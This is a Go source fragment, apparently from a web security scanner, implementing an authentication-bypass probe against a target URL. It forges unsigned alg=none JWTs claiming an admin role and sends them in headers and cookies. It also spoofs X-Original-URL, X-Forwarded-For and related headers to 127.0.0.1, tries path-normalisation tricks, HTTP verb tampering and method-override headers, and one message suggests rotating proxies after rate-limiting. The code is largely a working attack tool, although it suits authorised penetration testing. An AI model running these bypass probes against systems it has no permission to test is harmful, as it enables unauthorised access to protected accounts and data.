				for _, kw := range []string{"unauth", "forbid", "denied", "permission", "login", "log in", "sign in", "credential", "token", "expired", "session", "not allowed", "missing auth"} {
					if strings.Contains(low, kw) {
						return true
					}
				}
			}
		}
	}
	return false
}

func isAuthGateRedirect(status int, hdr http.Header) bool {
	if status < 300 || status >= 400 || hdr == nil {
		return false
	}
	loc := strings.ToLower(strings.TrimSpace(hdr.Get("Location")))
	if loc == "" {
		return false
	}
	for _, kw := range []string{"login", "signin", "sign-in", "auth", "sso", "oauth", "session", "denied", "unauth"} {
		if strings.Contains(loc, kw) {
			return true
		}
	}
	return false
}

// RunAuthBypass probes unauthenticated access, unsigned JWT alg=none/None/NONE forgery,
// header override spoofing (X-Original-URL/X-Rewrite-URL/X-Forwarded-For), and path normalization bypasses.
func RunAuthBypass(ctx context.Context, client *http.Client, targetURL, param, token string, opts ...TargetSpec) *Result {
	spec := firstSpec(opts)
	var probes []ProbeResult
	noRedir := *client
	noRedir.CheckRedirect = func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }
	method := strings.ToUpper(strings.TrimSpace(spec.Method))
	if method == "" {
		method = http.MethodGet
	}
	baseSpec := deriveSpec(spec, func(s *TargetSpec) {
		s.Method = method
		s.ParamIn = "header"
	})
	baseCode, baseBody, baseHdr, _, derr := doSpecProbe(ctx, &noRedir, targetURL, "", "", baseSpec)
	if derr != nil {
		return joinProbes("auth_bypass", token, probes, derr.Error())
	}
	isAuthBypassHTTPProof := func(statusCode int, hdr http.Header, body, probeMethod string) bool {
		if statusCode < 200 || statusCode >= 300 {
			return false
		}
		if strings.EqualFold(probeMethod, http.MethodOptions) {
			if hdr != nil && (hdr.Get("Access-Control-Allow-Methods") != "" || hdr.Get("Access-Control-Allow-Origin") != "" || hdr.Get("Allow") != "") {
				return false
			}
			if strings.TrimSpace(body) == "" {
				return false
			}
		}
		if hdr != nil && hdr.Get("WWW-Authenticate") != "" {
			return false
		}
		trimBody := strings.TrimSpace(body)
		if trimBody == "" {
			if strings.EqualFold(probeMethod, http.MethodHead) {
				return false
			}
			if statusCode == http.StatusNoContent || statusCode == http.StatusCreated || statusCode == http.StatusAccepted {
				return true
			}
			// Empty 200 OK on GET (e.g. unmapped path-normalization fallback) proves no protected data; allow empty 200 only on state-changing methods.
			return !strings.EqualFold(probeMethod, http.MethodGet) &&
				(baseCode == http.StatusUnauthorized || baseCode == http.StatusForbidden || isAuthGateRedirect(baseCode, baseHdr))
		}
		if reSoftAuthReject.MatchString(body) || isSoftJSONAuthDenial(body) {
			return false
		}
		if len(strings.TrimSpace(baseBody)) == 0 {
			lowB := strings.ToLower(trimBody)
			if strings.Contains(lowB, `<div id="root"`) || strings.Contains(lowB, `<div id="app"`) || strings.Contains(lowB, `__next_data__`) {
				return false
			}
		} else if normalizeBodyForDiff(body) == normalizeBodyForDiff(baseBody) {
			return false
		}
		return true
	}
	if baseCode == http.StatusTooManyRequests {
		return finalizeResultTelemetry(joinProbes("auth_bypass", token, probes, "基准请求触发 429 限流，建议降速或轮换代理后复测"), spec, true, true, retryAfterMsFromHeader(baseHdr))
	}
	if baseCode != http.StatusUnauthorized && baseCode != http.StatusForbidden && !isAuthGateRedirect(baseCode, baseHdr) {
		return joinProbes("auth_bypass", token, probes, "基准请求非 401/403，需多角色差异验证请配合 web_test_auth_matrix")
	}
	wafBlockedAuth := false
	rateLimitedAuth := false
	var retryAfterMs int64
	trackAuthStatus := func(code int, hdr http.Header) {
		trackProbeTelemetry(code, hdr, &wafBlockedAuth, &rateLimitedAuth, &retryAfterMs)
	}

	// 1. Unsigned JWT alg=none variants (Bearer + Cookie)
	noneTokens := []struct {
		label string
		jwt   string
	}{
		{"jwt_alg_none", "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiIsImlzX2FkbWluIjp0cnVlfQ."},
		{"jwt_alg_None", "eyJhbGciOiJOb25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9."},
	}
	for _, nt := range noneTokens {
		pSpec := deriveSpec(baseSpec, func(s *TargetSpec) {
			if s.Headers == nil {
				s.Headers = map[string]string{}
			}
			setHeaderCI(s.Headers, "Authorization", "Bearer "+nt.jwt)
		})
		if st2, b2, h2, _, err2 := doSpecProbe(ctx, &noRedir, targetURL, "", "", pSpec); err2 == nil {
			trackAuthStatus(st2, h2)
			hit := isAuthBypassHTTPProof(st2, h2, b2, method)
			probes = append(probes, ProbeResult{
				Name: nt.label, Injected: "Authorization: Bearer <" + nt.label + ">", Hit: hit,
				Detail: verdictText(hit, "401/403 端点接受未签名 JWT 返回 2xx", "服务端拒绝未签名 JWT"),
			})
			if hit {
				return finalizeResultTelemetry(joinProbes("auth_bypass", token, probes, nt.label+" accepted"), spec, wafBlockedAuth, rateLimitedAuth, retryAfterMs)
			}
		}
		// Cookie-carried JWT alg=none forgery (preserving non-token caller cookies)
		cSpec := deriveSpec(baseSpec, func(s *TargetSpec) {
			if s.Headers == nil {
				s.Headers = map[string]string{}
			}
			mergeCookieHeader(s.Headers, "token", nt.jwt)
			mergeCookieHeader(s.Headers, "session", nt.jwt)
			mergeCookieHeader(s.Headers, "jwt", nt.jwt)
		})
		if stC, bC, hC, _, errC := doSpecProbe(ctx, &noRedir, targetURL, "", "", cSpec); errC == nil {
			trackAuthStatus(stC, hC)
			hitC := isAuthBypassHTTPProof(stC, hC, bC, method)
			probes = append(probes, ProbeResult{
				Name: nt.label + "_cookie", Injected: "Cookie: jwt=<" + nt.label + ">", Hit: hitC,
				Detail: verdictText(hitC, "Cookie 携带未签名 JWT 绕过 401/403", "Cookie 未接受未签名 JWT"),
			})
			if hitC {
				return finalizeResultTelemetry(joinProbes("auth_bypass", token, probes, nt.label+" cookie accepted"), spec, wafBlockedAuth, rateLimitedAuth, retryAfterMs)
			}
		}
	}

	// 2. Proxy / URL override header bypasses & localhost IP spoofing
	uParsed, _ := url.Parse(targetURL)
	targetPath := "/"
	if uParsed != nil && uParsed.Path != "" {
		targetPath = uParsed.Path
	}
	bypassHdrs := []struct {
		name string
		hdr  string
		val  string
		url  string
	}{
		{"x_original_url", "X-Original-URL", targetPath, targetURL},
		{"x_rewrite_url", "X-Rewrite-URL", targetPath, targetURL},
		{"x_forwarded_for", "X-Forwarded-For", "127.0.0.1", targetURL},
		{"x_real_ip", "X-Real-IP", "127.0.0.1", targetURL},
		{"x_custom_ip_auth", "X-Custom-IP-Authorization", "127.0.0.1", targetURL},
	}
	for _, bh := range bypassHdrs {
		hSpec := deriveSpec(baseSpec, func(s *TargetSpec) {
			if s.Headers == nil {
				s.Headers = map[string]string{}
			}
			setHeaderCI(s.Headers, bh.hdr, bh.val)
		})
		if st2, b2, h2, _, err2 := doSpecProbe(ctx, &noRedir, bh.url, "", "", hSpec); err2 == nil {
			trackAuthStatus(st2, h2)
			hit := isAuthBypassHTTPProof(st2, h2, b2, method)
			probes = append(probes, ProbeResult{
				Name: bh.name, Injected: bh.hdr + ": " + bh.val, Hit: hit,
				Detail: verdictText(hit, "头部伪造 "+bh.hdr+" 成功绕过 401/403", "头部伪造未绕过"),
			})
			if hit {
				return finalizeResultTelemetry(joinProbes("auth_bypass", token, probes, "header override auth bypass: "+bh.hdr), spec, wafBlockedAuth, rateLimitedAuth, retryAfterMs)
			}
		}
	}

	// 3. Path normalization semicolon/dot tricks + HTTP verb tampering
	if uParsed != nil && targetPath != "/" {
		for _, normPath := range []string{
			strings.TrimRight(targetPath, "/") + "/..;" + targetPath,
			"/%2e" + targetPath,
			strings.TrimRight(targetPath, "/") + ";.js",
		} {
			normURL := *uParsed
			if strings.Contains(normPath, "%") {
				normURL.Path = strings.ReplaceAll(normPath, "%2e", ".")
				normURL.RawPath = normPath
			} else {
				normURL.Path = normPath
				normURL.RawPath = ""
			}
			if st2, b2, h2, _, err2 := doSpecProbe(ctx, &noRedir, normURL.String(), "", "", baseSpec); err2 == nil {
				trackAuthStatus(st2, h2)
				hit := isAuthBypassHTTPProof(st2, h2, b2, method)
				probes = append(probes, ProbeResult{
					Name: "path_norm_bypass", Injected: normPath, Hit: hit,
					Detail: verdictText(hit, "路径归一化解析差异绕过鉴权", "路径解析差异未绕过"),
				})
				if hit {
					return finalizeResultTelemetry(joinProbes("auth_bypass", token, probes, "path normalization bypass: "+normPath), spec, wafBlockedAuth, rateLimitedAuth, retryAfterMs)
				}
			}
		}
	}
	if method != http.MethodHead && method != http.MethodOptions {
		for _, verb := range []string{http.MethodPost, http.MethodPut, http.MethodPatch, http.MethodOptions} {
			vSpec := deriveSpec(baseSpec, func(s *TargetSpec) { s.Method = verb })
			if st2, b2, h2, _, err2 := doSpecProbe(ctx, &noRedir, targetURL, "", "", vSpec); err2 == nil {
				trackAuthStatus(st2, h2)
				hit := isAuthBypassHTTPProof(st2, h2, b2, verb)
				probes = append(probes, ProbeResult{
					Name: "verb_tampering", Injected: verb, Hit: hit,
					Detail: verdictText(hit, "HTTP 方法篡改 "+verb+" 绕过鉴权返回 2xx", "方法篡改未绕过"),
				})
				if hit {
					return finalizeResultTelemetry(joinProbes("auth_bypass", token, probes, "http verb tampering bypass: "+verb), spec, wafBlockedAuth, rateLimitedAuth, retryAfterMs)
				}
			}
		}
	}
	if len(spec.CustomPayloads) > 0 || len(spec.HintPayloads) > 0 {
		seeds := append(append([]string(nil), spec.CustomPayloads...), spec.HintPayloads...)
		for _, tok := range seeds {
			cSpec := deriveSpec(baseSpec, func(s *TargetSpec) {
				if s.Headers == nil {
					s.Headers = map[string]string{}
				}
				setHeaderCI(s.Headers, "Authorization", "Bearer "+strings.TrimPrefix(tok, "Bearer "))
			})
			if st2, b2, h2, _, err2 := doSpecProbe(ctx, &noRedir, targetURL, "", "", cSpec); err2 == nil {
				trackAuthStatus(st2, h2)
				hit := isAuthBypassHTTPProof(st2, h2, b2, method)
				probes = append(probes, ProbeResult{
					Name: "custom_auth_bypass", Injected: tok, Hit: hit,
					Detail: verdictText(hit, "自定义认证绕过载荷返回 2xx", "未绕过"),
				})
				if hit {
					return finalizeResultTelemetry(joinProbes("auth_bypass", token, probes, "custom payload auth bypass"), spec, wafBlockedAuth, rateLimitedAuth, retryAfterMs)
				}
			}
		}
	}
	// Adaptive path normalization + X-HTTP-Method-Override if WAF/ACL still returning 403/406
	if baseCode == http.StatusForbidden || baseCode == http.StatusNotAcceptable {
		for _, altVerb := range []string{"GET", "POST", "PUT", "PATCH"} {
			oSpec := deriveSpec(baseSpec, func(s *TargetSpec) {
				s.Method = http.MethodPost
				if s.Headers == nil {
					s.Headers = map[string]string{}
				}
				setHeaderCI(s.Headers, "X-HTTP-Method-Override", altVerb)
				setHeaderCI(s.Headers, "X-Originating-IP", "127.0.0.1")
			})
			if st2, b2, h2, _, err2 := doSpecProbe(ctx, &noRedir, targetURL, "", "", oSpec); err2 == nil {
				trackAuthStatus(st2, h2)
				hit := isAuthBypassHTTPProof(st2, h2, b2, http.MethodPost)
				probes = append(probes, ProbeResult{
					Name: "waf_acl_override_" + altVerb, Injected: "X-HTTP-Method-Override: " + altVerb, Hit: hit,
					Detail: verdictText(hit, "WAF/ACL 方法覆写绕过成功", "未绕过"),
				})
				if hit {
					return finalizeResultTelemetry(joinProbes("auth_bypass", token, probes, "WAF ACL override auth bypass"), spec, wafBlockedAuth, rateLimitedAuth, retryAfterMs)
				}
			}
		}
	}
	return finalizeResultTelemetry(joinProbes("auth_bypass", token, probes, "需多角色差异验证请配合 web_test_auth_matrix"), spec, wafBlockedAuth, rateLimitedAuth, retryAfterMs)
}

func absDiff(a, b int) int {
	if a > b {
		return a - b
	}
	return b - a
}
